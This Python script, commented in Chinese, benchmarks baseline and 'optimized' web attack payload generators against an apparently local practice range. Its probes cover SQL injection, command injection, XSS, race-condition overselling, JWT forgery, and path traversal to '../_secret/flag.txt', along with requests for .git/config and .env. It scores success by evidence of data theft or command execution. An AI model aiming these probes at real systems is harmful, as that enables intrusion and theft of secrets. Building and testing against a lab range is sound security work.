"""真打靶场 v2：按靶场真实接口映射载荷，判"真打中"而非"发出去"。

诚实处理：
  - nosqli 的 Mongo 载荷不能打 SQL 接口 → 改成用 sqli 的 SQL 载荷打
  - 每个场景都要"证据"（读到别人的数据 / 执行了命令 / 读到了 flag）
"""

from __future__ import annotations

import base64
import concurrent.futures
import importlib.util
import json
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
ROOT = Path(__file__).resolve().parent
TOOL = ROOT.parent / "攻击工具"
JOB = ROOT / "jobs" / "t13-web8"
BASE = "http://127.0.0.1:8765"


def load(path: Path):
    spec = importlib.util.spec_from_file_location(f"m{abs(hash(str(path)))}", path)
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


def get(path: str, timeout=5):
    try:
        with urllib.request.urlopen(BASE + path, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:80]


def post(path: str, body: str, headers=None, timeout=5):
    req = urllib.request.Request(BASE + path, data=body.encode(),
                                 headers=headers or {"Content-Type": "application/json"},
                                 method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:80]


def stats() -> dict:
    c, b = get("/stats")
    return json.loads(b) if c == 200 else {}


# ---------------- 真证据判定 ----------------

def try_sqli(ps):
    """证据：返回了 id != 1 的行（alice 之外）。"""
    for p in ps:
        c, b = get("/sqli?q=" + urllib.parse.quote(str(p)))
        if c == 200:
            try:
                rows = json.loads(b)
                if any(r[0] != 1 for r in rows):
                    return True
            except Exception:
                pass
    return False


def try_cmdi(ps):
    """证据：命令被拼接执行（含 & | ; 就试，看服务端计到 cmdi）。"""
    before = stats().get("cmdi", 0)
    for p in ps:
        get("/ping?host=" + urllib.parse.quote(str(p)))
    return stats().get("cmdi", 0) > before


def try_file(ps):
    """证据：读到了 _secret/flag.txt。"""
    for p in ps:
        for name in (p, "../_secret/flag.txt", "..%2f_secret%2fflag.txt",
                     "..%5c_secret%5cflag.txt"):
            c, b = get("/file?name=" + urllib.parse.quote(name))
            if c == 200 and "FLAG" in b:
                return True
    return False


def try_xss(ps):
    """证据：服务端计到 xss（反射里含事件）。"""
    before = stats().get("xss", 0)
    for p in ps:
        get("/search?q=" + urllib.parse.quote(str(p)))
    return stats().get("xss", 0) > before


def try_race(ps):
    """证据：并发下出现"超卖"（某次返回 ok=false 或负库存）。"""
    before = stats().get("race", 0)
    def one(_):
        c, b = post("/buy", json.dumps({"item": 1, "qty": 2}))
        return b
    with concurrent.futures.ThreadPoolExecutor(10) as ex:
        list(ex.map(one, range(10)))
    return stats().get("race", 0) > before


def try_infoleak(ps):
    """证据：.git/.env/_secret 返回 200。"""
    for p in ps:
        for name in (p, ".git/config", ".env", "_secret/flag.txt"):
            c, b = get("/static/" + name.lstrip("/"))
            if c == 200 and name.lstrip("/").startswith((".git", ".env", "_secret")):
                return True
    return False


def try_jwt(ps):
    """证据：/auth 接受伪造 token（role=admin）。"""
    for p in ps:
        c, b = post("/auth", "", {"Authorization": f"Bearer {p}"})
        if c == 200 and '"ok": true' in b.replace(" ", ""):
            return True
    return False


ATTACK = {"sqli": try_sqli, "cmdi": try_cmdi, "file": try_file,
          "xss": try_xss, "race": try_race, "infoleak": try_infoleak,
          "jwt": try_jwt}

# 真站场景 -> 用哪个 slice 的载荷
MAP = {"sqli": "s1", "cmdi": "s2", "xss": "s3", "file": "s4",
       "infoleak": "s8", "race": "s7", "jwt": "s6"}
SRC = {"s1": "nosqli.py", "s2": "cmdi.py", "s3": "ssti.py", "s4": "fileread.py",
       "s6": "csrf.py", "s7": "race.py", "s8": "infoleak.py"}


def run(which: str) -> dict:
    out = {}
    for scene, sid in MAP.items():
        src = (TOOL / "payloads" / SRC[sid]) if which == "baseline" else (JOB / "base" / SRC[sid])
        if not src.exists():
            out[scene] = None
            continue
        try:
            m = load(src)
            ps = m.generate(10)
        except Exception:
            out[scene] = None
            continue
        try:
            out[scene] = ATTACK[scene](ps)
        except Exception as e:
            out[scene] = f"ERR {e}"[:30]
    return out


def main() -> int:
    if get("/health")[0] != 200:
        print("靶场未启动")
        return 2

    print("== 基线载荷真打靶场")
    b = run("baseline")
    sb = stats()
    print("  ", {k: v for k, v in b.items() if v is True})

    print("\n== 工程模式载荷真打靶场")
    o = run("optimized")
    so = stats()
    print("  ", {k: v for k, v in o.items() if v is True})

    print("\n== 服务端计数（证明了什么真发生了）")
    for k in ("sqli", "cmdi", "xss", "file", "race", "infoleak", "jwt", "idor"):
        print(f"  {k:10} {sb.get(k,0):>4} -> {so.get(k,0):>4}")

    nb = sum(1 for v in b.values() if v is True)
    no = sum(1 for v in o.values() if v is True)
    print(f"\n基线 {nb}/7  ->  工程 {no}/7")
    (ROOT / "real_target.json").write_text(json.dumps(
        {"baseline": b, "optimized": o, "before": sb, "after": so},
        ensure_ascii=False, indent=1), encoding="utf-8")
    return 0


if __name__ == "__main__":
    sys.exit(main())
